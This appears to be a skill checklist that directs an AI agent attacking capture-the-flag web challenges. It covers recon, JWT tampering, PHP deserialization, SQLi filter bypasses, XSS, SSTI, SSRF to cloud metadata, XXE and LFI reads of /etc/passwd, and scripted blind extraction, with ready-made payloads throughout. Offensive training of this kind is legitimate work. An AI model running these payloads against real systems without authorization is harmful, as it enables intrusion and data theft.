# Web Security Skill Checklist

You are attacking a web application. Follow the phases below; keep the Blackboard updated (`update_blackboard`) whenever you discover a route, credential, tech stack, or confirmed dead end.

## Phase 0 — Recon & Attack Surface Mapping
- First request: `http_client` GET `/` with `follow_redirects=true`. Note status, `Final-URL`, `Server`/`X-Powered-By` headers, `Set-Cookie`, HTML forms, comments, and `<script src=...>`.
- Fetch referenced JS files and probe common paths (`/robots.txt`, `/sitemap.xml`, `/admin`, `/login`, `/api`, `/swagger.json`, `/openapi.json`, `/health`, `/debug`).
- Record EVERY endpoint as a Blackboard target (`entry_type=target`, `surface_type=http_route`, `target_status=untested` -> `probing` -> `exploited` or `dead`).
- If source code or large responses are saved to `full_log_path`, inspect them with `code_inspect` (`read_lines`) or parse cleanly with `python_exec` (`html.parser`, `re`).

## Phase 1 — Auth, Session, JWT & PHP Quirks
- **Login / Registration / IDOR**: Map fields, error differences, password reset, and API endpoints. Replay requests swapping IDs/roles (`uid`, `user_id`, `role`, `is_admin`, `X-Admin-Token`, `X-Forwarded-For: 127.0.0.1`).
- **JWT Tampering (use `python_exec`, do NOT guess manually)**:
  - Decode header & payload immediately in `python_exec`.
  - Test in order: (1) `alg=none` / `None` / `NONE` with empty signature (`header.payload.`); (2) HS256 weak-secret brute-force via `python_exec` (try common secrets: `secret`, `password`, `123456`, `key`, `jwt_secret`, `changeme`, app/challenge words); (3) `kid` path traversal (`../../dev/null` signed with empty key) or `kid` SQLi; (4) `RS256 -> HS256` algorithm confusion if `/jwks.json` or public key is exposed.
- **PHP Deserialization & Type Juggling**:
  - Watch for `O:N:"Class":...`, URL-encoded/base64-encoded (`Tzo...`) cookies or hidden params, or `a:N:{...}`.
  - Check PHP error pages/comments for class names & magic methods (`__destruct`, `__wakeup`, `__toString`); use `python_exec` to craft and URL/base64-encode serialized payloads accurately.
  - Test PHP loose comparison (`0e...` magic hashes, `password[]=...` array bypass, JSON `true`/`0` type juggling).
- **Business logic**: negative values, step skipping, race-friendly double-submit (`python_exec` concurrent requests).

## Phase 2 — Injection & Vulnerability Families (Automate with `python_exec`!)
Detect with a minimal probe, then immediately automate extraction with `python_exec` instead of wasting 15 manual `http_client` turns:
- **SQLi (Error / Union / Blind / Allowlist)**:
  - Error/Boolean probes: `'`, `"`, `')`, `1 OR 1=1`, `1' AND '1'='1` vs `1' AND '1'='2`.
  - **Blind SQLi (Boolean or Time-based)**: NEVER extract characters one by one across multiple turns! Write ONE `python_exec` binary-search script (`ASCII 32..126`, ~7 requests/char) using `urllib.request` or `httpx` to dump database/table/flag in a single tool call.
  - **SQLi Allowlist / Filter Bypass**:
    - Space blocked -> `/**/`, `%09`, `%0a`, `%0b`, parentheses `SELECT(1)FROM(users)`;
    - `=` blocked -> `LIKE`, `REGEXP`, `RLIKE`, `IN(...)`, `BETWEEN`, `<`/`>`;
    - Quotes blocked -> hex `0x61646d696e` or `CHAR(97,100,...)`;
    - `UNION`/`SELECT` filtered -> mixed case, inline comments `/*!50000UNION*/`, error-based `extractvalue`/`updatexml`, or `CASE WHEN (...) THEN ... ELSE ... END` / `IIF(...)` (SQLite).
- **XSS / Cross-Site / Headless Bot Triggers**:
  - Inspect forms, query params, DOM sinks (`innerHTML`, `eval`, `document.write`), and check whether submitting a payload triggers a server-side bot/verifier (look for `/visit`, `/report`, `/xss*`, `/page`, or response messages like `Congratulations`, `Triggered`, or headless browser verification).
  - Test minimal context-matched probes first (`<script>alert(1)</script>`, `<img src=x onerror=alert(1)>`, `"><svg onload=alert(1)>`, `javascript:alert(1)`, event handlers in attribute context) and read the FULL response (often the verifier returns the flag directly in HTTP response or redirects!).
  - If an admin bot visits your URL and needs an internal callback, remember the target reaches your local container IP (not external internet) — if needed, spin up a short-lived `python_exec` HTTP listener bound to `0.0.0.0` on a high port and pass your host/tun IP.
- **SSTI**: `{{7*7}}`, `${7*7}`, `<%= 7*7 %>` (Jinja2/Twig/FreeMarker/ERB); escalate Jinja2 via `cycler`/`lipsum`/`__globals__` chains.
- **SSRF**: `http://127.0.0.1/`, `http://localhost/`, `http://169.254.169.254/`, `file:///etc/passwd`; watch 3xx with `follow_redirects=false`.
- **Deserialization / XXE / LFI / File Upload**: `<!DOCTYPE x [<!ENTITY e SYSTEM "file:///etc/passwd">]><x>&e;</x>`; traversal `../../../../etc/passwd`, `php://filter/convert.base64-encode/resource=...`; upload double extensions / `.htaccess` / SVG.

## Phase 3 — WAF Detection & Evasion
- Fingerprint blocked keywords/chars by sending trivial variants, then rotate encoding/syntax (`URL/double-encode`, `/**/`, parameter pollution, alternate verbs, JSON vs form body).

## Phase 4 — Multi-Flag Rhythm
- After `PARTIAL FLAG ACCEPTED`, return to untested Blackboard targets and adjacent endpoints/roles. Verify flag evidence via tool output before `submit_flag`.
